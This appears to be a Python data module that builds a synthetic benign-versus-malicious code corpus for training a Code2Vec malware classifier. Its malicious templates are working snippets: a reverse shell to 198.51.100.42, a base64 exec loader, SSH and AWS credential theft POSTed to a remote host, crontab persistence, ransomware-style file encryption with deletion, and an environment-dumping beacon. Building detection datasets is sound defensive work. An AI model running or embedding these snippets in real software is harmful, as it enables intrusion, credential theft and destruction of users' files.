"""
Dataset generation and loading for Code2Vec malware classification.
Generates diverse, syntactically valid Python programs (benign vs malicious)
and also supports loading external JSONL or directory datasets.
"""

import ast
import json
import random
from pathlib import Path
from typing import Dict, List, Optional, Tuple
import torch
from torch.utils.data import Dataset, DataLoader

from data.ast_extractor import Code2VecVocabulary, extract_path_contexts


_BENIGN_VAR_POOLS = [
    ["items", "records", "entries", "rows", "values", "elements"],
    ["result", "output", "summary", "total", "acc", "buffer"],
    ["cfg", "settings", "options", "params", "schema", "meta"],
    ["idx", "count", "offset", "limit", "step", "cursor"],
    ["path", "filepath", "target_dir", "log_path", "cache_file"],
]

_MAL_VAR_POOLS = [
    ["sock", "conn", "channel", "stream", "peer", "endpoint"],
    ["payload", "blob", "encoded", "stub", "shellcode", "cmd_bytes"],
    ["secret", "token_data", "cred_blob", "key_dump", "harvested"],
    ["host", "c2_addr", "remote_ip", "beacon_url", "relay"],
    ["proc", "handle", "task", "daemon", "worker"],
]


def _pick(rng: random.Random, pool: List[str]) -> str:
    return rng.choice(pool)


def _generate_benign_sample(rng: random.Random, variant: int) -> str:
    v0 = _pick(rng, _BENIGN_VAR_POOLS[0])
    v1 = _pick(rng, _BENIGN_VAR_POOLS[1])
    v2 = _pick(rng, _BENIGN_VAR_POOLS[2])
    v3 = _pick(rng, _BENIGN_VAR_POOLS[3])
    v4 = _pick(rng, _BENIGN_VAR_POOLS[4])
    thresh = rng.randint(5, 100)
    scale = rng.randint(2, 10)

    templates = [
        # 1. Data aggregation & statistics
        f"""
def compute_metrics({v0}, {v2}=None):
    {v1} = 0
    {v3} = 0
    for item in {v0}:
        if isinstance(item, (int, float)) and item > {thresh}:
            {v1} += item * {scale}
            {v3} += 1
    if {v3} == 0:
        return 0.0
    return {v1} / {v3}
""",
        # 2. Config validation & normalization
        f"""
def validate_config({v2}):
    required = ["host", "port", "timeout"]
    {v1} = {{}}
    for key in required:
        if key not in {v2}:
            raise ValueError(f"Missing key: {{key}}")
        {v1}[key] = {v2}[key]
    {v1}["retries"] = {v2}.get("retries", {scale})
    return {v1}
""",
        # 3. Safe file line counter / log parser
        f"""
def parse_log_lines({v4}, max_lines={thresh}):
    {v1} = []
    with open({v4}, "r", encoding="utf-8") as fh:
        for {v3}, line in enumerate(fh):
            if {v3} >= max_lines:
                break
            cleaned = line.strip()
            if cleaned and not cleaned.startswith("#"):
                {v1}.append(cleaned)
    return {v1}
""",
        # 4. In-memory LRU-style cache lookup
        f"""
def cached_transform({v0}, cache_store):
    {v1} = []
    for elem in {v0}:
        if elem in cache_store:
            {v1}.append(cache_store[elem])
        else:
            computed = elem * {scale} + {thresh}
            cache_store[elem] = computed
            {v1}.append(computed)
    return {v1}
""",
        # 5. CSV / JSON record filtering
        f"""
def filter_records({v0}, min_score={thresh}):
    {v1} = []
    for rec in {v0}:
        score = rec.get("score", 0)
        active = rec.get("active", True)
        if active and score >= min_score:
            {v1}.append({{"id": rec.get("id"), "score": score}})
    {v1}.sort(key=lambda x: x["score"], reverse=True)
    return {v1}
""",
        # 6. Paginated batch chunker
        f"""
def batch_items({v0}, batch_size={scale}):
    if batch_size <= 0:
        raise ValueError("batch_size must be positive")
    {v1} = []
    for {v3} in range(0, len({v0}), batch_size):
        chunk = {v0}[{v3}:{v3} + batch_size]
        {v1}.append(chunk)
    return {v1}
""",
    ]
    return templates[variant % len(templates)].strip()


def _generate_malicious_sample(rng: random.Random, variant: int) -> str:
    s0 = _pick(rng, _MAL_VAR_POOLS[0])
    s1 = _pick(rng, _MAL_VAR_POOLS[1])
    s2 = _pick(rng, _MAL_VAR_POOLS[2])
    s3 = _pick(rng, _MAL_VAR_POOLS[3])
    s4 = _pick(rng, _MAL_VAR_POOLS[4])
    port = rng.choice([4444, 8080, 9001, 1337, 5555])
    sleep_sec = rng.randint(5, 60)

    templates = [
        # 1. Reverse shell / C2 socket loop
        f"""
import socket
import subprocess

def connect_remote({s3}="198.51.100.42", port={port}):
    {s0} = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    {s0}.connect(({s3}, port))
    while True:
        {s1} = {s0}.recv(4096).decode("utf-8")
        if {s1}.strip() == "exit":
            break
        {s4} = subprocess.Popen({s1}, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        out, err = {s4}.communicate()
        {s0}.sendall(out + err)
    {s0}.close()
""",
        # 2. Obfuscated dynamic code execution loader
        f"""
import base64
import zlib

def load_stage({s1}):
    raw = base64.b64decode({s1})
    decompressed = zlib.decompress(raw)
    namespace = {{"__name__": "__main__"}}
    exec(compile(decompressed, "<mem>", "exec"), namespace)
    return namespace
""",
        # 3. Credential / SSH key harvesting & exfiltration
        f"""
import os
import urllib.request

def collect_credentials({s3}="http://198.51.100.77:{port}/upload"):
    targets = [os.path.expanduser("~/.ssh/id_rsa"), os.path.expanduser("~/.aws/credentials")]
    {s2} = []
    for path in targets:
        if os.path.exists(path):
            with open(path, "rb") as fh:
                {s2}.append(fh.read())
    {s1} = b"\\n".join({s2})
    req = urllib.request.Request({s3}, data={s1}, method="POST")
    urllib.request.urlopen(req, timeout={sleep_sec})
""",
        # 4. Persistence via crontab / startup script
        f"""
import os
import subprocess

def install_persistence(agent_path):
    cron_line = f"@reboot python3 {{agent_path}}\\n"
    {s4} = subprocess.run(["crontab", "-l"], capture_output=True, text=True)
    current = {s4}.stdout if {s4}.returncode == 0 else ""
    if agent_path not in current:
        updated = current + cron_line
        proc = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE, text=True)
        proc.communicate(updated)
    return True
""",
        # 5. Directory traversal encryption (ransomware pattern)
        f"""
import os
import hashlib

def encrypt_tree(root_dir, key_seed="secret_seed"):
    key = hashlib.sha256(key_seed.encode()).digest()
    for dirpath, _, filenames in os.walk(root_dir):
        for fname in filenames:
            if fname.endswith((".txt", ".docx", ".pdf")):
                fpath = os.path.join(dirpath, fname)
                with open(fpath, "rb") as fh:
                    data = fh.read()
                enc = bytes(b ^ key[i % len(key)] for i, b in enumerate(data))
                with open(fpath + ".locked", "wb") as out:
                    out.write(enc)
                os.remove(fpath)
""",
        # 6. Environment & process reconnaissance beacon
        f"""
import os
import platform
import json
import urllib.request

def send_beacon({s3}="http://198.51.100.99:{port}/beacon"):
    {s2} = {{
        "user": os.environ.get("USERNAME", os.environ.get("USER", "unknown")),
        "host": platform.node(),
        "os": platform.platform(),
        "env": dict(os.environ),
    }}
    {s1} = json.dumps({s2}).encode("utf-8")
    req = urllib.request.Request({s3}, data={s1}, method="POST")
    urllib.request.urlopen(req, timeout={sleep_sec})
""",
    ]
    return templates[variant % len(templates)].strip()


def generate_code_malware_corpus(
    num_samples: int = 600,
    seed: int = 42,
) -> Tuple[List[str], List[int]]:
    """
    Generate a balanced dataset of syntactically valid Python programs.
    Returns (sources, labels) where 0 = benign, 1 = malicious.
    """
    rng = random.Random(seed)
    sources: List[str] = []
    labels: List[int] = []
    half = num_samples // 2

    for i in range(half):
        src_b = _generate_benign_sample(rng, i)
        ast.parse(src_b)
        sources.append(src_b)
        labels.append(0)

        src_m = _generate_malicious_sample(rng, i)
        ast.parse(src_m)
        sources.append(src_m)
        labels.append(1)

    combined = list(zip(sources, labels))
    rng.shuffle(combined)
    sources, labels = zip(*combined)
    return list(sources), list(labels)


def load_jsonl_corpus(path: str, seed: int = 42) -> Tuple[List[str], List[int]]:
    """
    Load an external JSONL dataset with 'code', 'label', and optional 'pair_id' fields.
    When 'pair_id' is present, groups by pair_id and shuffles groups so that
    vulnerable/fixed pairs are never split across train/val/test.
    """
    import warnings
    from collections import defaultdict

    groups = defaultdict(list)
    ungrouped = []
    with warnings.catch_warnings():
        warnings.simplefilter("ignore", SyntaxWarning)
        with open(path, "r", encoding="utf-8") as fh:
            for line in fh:
                if not line.strip():
                    continue
                row = json.loads(line)
                code = row["code"]
                label = int(row["label"])
                try:
                    ast.parse(code)
                except SyntaxError:
                    continue
                if "pair_id" in row:
                    groups[row["pair_id"]].append((code, label))
                else:
                    ungrouped.append((code, label))

    rng = random.Random(seed)
    if groups:
        group_keys = list(groups.keys())
        rng.shuffle(group_keys)
        ordered = [item for k in group_keys for item in groups[k]]
    else:
        ordered = ungrouped
        rng.shuffle(ordered)

    if not ordered:
        return [], []
    s, l = zip(*ordered)
    return list(s), list(l)


class CodeMalwareDataset(Dataset):
    """PyTorch Dataset storing AST path-context tensors and raw source code."""

    def __init__(
        self,
        sources: List[str],
        labels: List[int],
        vocab: Code2VecVocabulary,
        max_contexts: int = 128,
        max_path_len: int = 8,
    ):
        self.sources = sources
        self.labels = labels
        self.vocab = vocab
        self.max_contexts = max_contexts
        self.max_path_len = max_path_len

        self.contexts_list: List[torch.Tensor] = []
        self.masks_list: List[torch.Tensor] = []
        for src in sources:
            ctx, msk = vocab.encode_source(
                src, max_contexts=max_contexts, max_path_len=max_path_len
            )
            self.contexts_list.append(ctx)
            self.masks_list.append(msk)

    def __len__(self) -> int:
        return len(self.sources)

    def __getitem__(self, idx: int) -> Tuple[torch.Tensor, torch.Tensor, torch.Tensor, int]:
        return (
            self.contexts_list[idx],
            self.masks_list[idx],
            torch.tensor(self.labels[idx], dtype=torch.long),
            idx,
        )


def build_datasets(
    num_samples: int = 600,
    max_contexts: int = 128,
    max_path_len: int = 8,
    seed: int = 42,
    jsonl_path: Optional[str] = "data/dataset.jsonl",
) -> Dict[str, object]:
    """
    Build train/val/test CodeMalwareDataset splits and fitted Code2VecVocabulary.
    """
    if jsonl_path and Path(jsonl_path).exists():
        sources, labels = load_jsonl_corpus(jsonl_path, seed=seed)
    else:
        sources, labels = generate_code_malware_corpus(num_samples=num_samples, seed=seed)

    n = len(sources)
    n_train = int(0.70 * n)
    n_val = int(0.15 * n)

    train_src, train_lbl = sources[:n_train], labels[:n_train]
    val_src, val_lbl = sources[n_train:n_train + n_val], labels[n_train:n_train + n_val]
    test_src, test_lbl = sources[n_train + n_val:], labels[n_train + n_val:]

    # Fit vocabulary strictly on training split to prevent data leakage
    train_raw_ctx = [
        extract_path_contexts(s, max_contexts=max_contexts, max_path_len=max_path_len)
        for s in train_src
    ]
    vocab = Code2VecVocabulary(max_token_vocab=10000, max_path_vocab=10000).fit(train_raw_ctx)

    train_ds = CodeMalwareDataset(train_src, train_lbl, vocab, max_contexts, max_path_len)
    val_ds = CodeMalwareDataset(val_src, val_lbl, vocab, max_contexts, max_path_len)
    test_ds = CodeMalwareDataset(test_src, test_lbl, vocab, max_contexts, max_path_len)

    return {
        "vocab": vocab,
        "train": train_ds,
        "val": val_ds,
        "test": test_ds,
    }


def make_loader(dataset: CodeMalwareDataset, batch_size: int = 32, shuffle: bool = False) -> DataLoader:
    return DataLoader(dataset, batch_size=batch_size, shuffle=shuffle)
